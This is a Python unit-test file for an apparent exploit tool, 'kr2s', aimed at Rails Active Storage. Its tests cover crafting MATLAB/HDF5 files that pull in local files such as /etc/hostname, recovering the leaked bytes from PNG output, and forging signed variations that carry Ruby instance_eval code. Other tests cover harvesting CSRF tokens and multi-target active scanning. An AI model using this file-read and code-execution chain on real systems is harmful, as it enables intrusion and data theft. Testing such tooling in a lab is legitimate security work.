from __future__ import annotations

import argparse
import base64
import binascii
import importlib.util
import json
import pathlib
import struct
import sys
import tempfile
import unittest
import zlib
from unittest import mock


ROOT = pathlib.Path(__file__).resolve().parents[1]
SPEC = importlib.util.spec_from_file_location("kr2s", ROOT / "kr2s.py")
assert SPEC and SPEC.loader
kr2s = importlib.util.module_from_spec(SPEC)
sys.modules[SPEC.name] = kr2s
SPEC.loader.exec_module(kr2s)


def png_chunk(kind: bytes, data: bytes) -> bytes:
    checksum = binascii.crc32(kind + data) & 0xFFFF_FFFF
    return struct.pack(">I", len(data)) + kind + data + struct.pack(">I", checksum)


def grayscale_png(width: int, height: int, pixels: bytes) -> bytes:
    assert len(pixels) == width * height
    rows = b"".join(
        b"\x00" + pixels[y * width : (y + 1) * width] for y in range(height)
    )
    header = struct.pack(">IIBBBBB", width, height, 8, 0, 0, 0, 0)
    return (
        b"\x89PNG\r\n\x1a\n"
        + png_chunk(b"IHDR", header)
        + png_chunk(b"IDAT", zlib.compress(rows))
        + png_chunk(b"IEND", b"")
    )


class MatPayloadTests(unittest.TestCase):
    def test_template_fields_are_patched(self) -> None:
        payload = kr2s.craft_mat_external("/etc/hostname", 2, 3, 7)

        self.assertEqual(len(payload), 6120)
        self.assertEqual(payload[:10], b"MATLAB 5.0")
        self.assertEqual(payload[124:128], b"\x00\x02IM")
        self.assertEqual(payload[512:516], b"\x89HDF")
        self.assertEqual(payload[1624:1637], b"/etc/hostname")
        values = [
            int.from_bytes(payload[offset : offset + 8], "little")
            for offset in (1344, 1360, 1352, 1368, 1448, 1456, 1482)
        ]
        self.assertEqual(values, [2, 2, 3, 3, 7, 6, 6])

    def test_rejects_invalid_payload_parameters(self) -> None:
        for path in ("relative", "/bad\x00path"):
            with self.subTest(path=path), self.assertRaises(kr2s.Kr2sError):
                kr2s.craft_mat_external(path)
        with self.assertRaises(kr2s.Kr2sError):
            kr2s.craft_mat_external("/etc/hostname", 0, 1)
        with self.assertRaises(kr2s.Kr2sError):
            kr2s.craft_mat_external("/etc/hostname", 1, 1, -1)


class EncodingTests(unittest.TestCase):
    def test_active_storage_signature(self) -> None:
        signed = kr2s.sign_active_storage("a" * 64, b"hello")
        self.assertEqual(
            signed,
            "aGVsbG8=--ac3687e8e5c49dc3999c72bbdab00a9c3091159d",
        )

    def test_signed_ruby_variation(self) -> None:
        ruby = 'File.write("/tmp/kr2s", "ok");self'
        signed = kr2s.sign_ruby_variation("a" * 64, ruby)
        encoded, signature = signed.split("--", 1)
        payload = base64.b64decode(encoded)

        self.assertEqual(
            json.loads(payload),
            {"_rails": {"data": {"instance_eval": ruby}, "pur": "variation"}},
        )
        self.assertEqual(
            signed, kr2s.sign_active_storage("a" * 64, payload)
        )
        self.assertEqual(len(signature), 40)

    def test_png_recovery_transposes_matio_pixels(self) -> None:
        expected = b"abcdef"
        raster_pixels = b"adbecf"
        png = grayscale_png(2, 3, raster_pixels)

        self.assertEqual(kr2s.recover_bytes(png, 2, 3), expected)

    def test_png_recovery_rejects_changed_geometry(self) -> None:
        png = grayscale_png(2, 3, b"adbecf")
        with self.assertRaisesRegex(kr2s.Kr2sError, "geometry changed"):
            kr2s.recover_bytes(png, 3, 2)


class TargetTests(unittest.TestCase):
    def test_normalizes_valid_origin(self) -> None:
        target = kr2s.Target("https://example.test/app/")
        self.assertEqual(target.base, "https://example.test/app")
        self.assertEqual(target.url("/health"), "https://example.test/app/health")

    def test_rejects_ambiguous_target_urls(self) -> None:
        for url in (
            "example.test",
            "ftp://example.test",
            "https://user@example.test",
            "https://example.test/?next=bad",
        ):
            with self.subTest(url=url), self.assertRaises(kr2s.Kr2sError):
                kr2s.Target(url)


class ScanTests(unittest.TestCase):
    PAGE = (
        '<meta name="csrf-token" content="csrf123">'
        '<img src="/rails/active_storage/representations/redirect/'
        'signed-blob/variation%2Fkey/photo.png">'
    )

    def test_extracts_page_tokens(self) -> None:
        self.assertEqual(kr2s.ActiveStorageClient.extract_csrf(self.PAGE), "csrf123")
        self.assertEqual(
            kr2s.ActiveStorageClient.extract_variation_key(self.PAGE),
            "variation/key",
        )

    def test_loads_and_deduplicates_target_file(self) -> None:
        with tempfile.TemporaryDirectory() as directory:
            path = pathlib.Path(directory, "targets.txt")
            path.write_text(
                "# lab targets\n127.0.0.1:3000\nhttps://example.test\n127.0.0.1:3000\n",
                encoding="utf-8",
            )
            self.assertEqual(
                kr2s._load_scan_targets(str(path)),
                ["http://127.0.0.1:3000", "https://example.test"],
            )

    def test_passive_scan_reports_surface_without_upload(self) -> None:
        response = kr2s.HttpResponse(200, {}, self.PAGE.encode(), "OK", "test")
        target = mock.Mock(base="https://example.test")
        target.get.return_value = response
        arguments = argparse.Namespace(
            active=False,
            entry="/",
            harvest_url=None,
        )

        with mock.patch.object(kr2s, "_target_from_arguments", return_value=target):
            result = kr2s._scan_one("https://example.test", arguments)

        self.assertEqual(result["status"], "SURFACE_FOUND")
        self.assertTrue(result["csrf_token"])
        self.assertTrue(result["variation_key"])
        target.get.assert_called_once_with("/")

    def test_scan_parser_requires_explicit_active_mode(self) -> None:
        passive = kr2s.build_parser().parse_args(["scan", "example.test"])
        active = kr2s.build_parser().parse_args(
            ["scan", "targets.txt", "--active", "--threads", "4"]
        )

        self.assertFalse(passive.active)
        self.assertTrue(active.active)
        self.assertEqual(active.threads, 4)


if __name__ == "__main__":
    unittest.main()
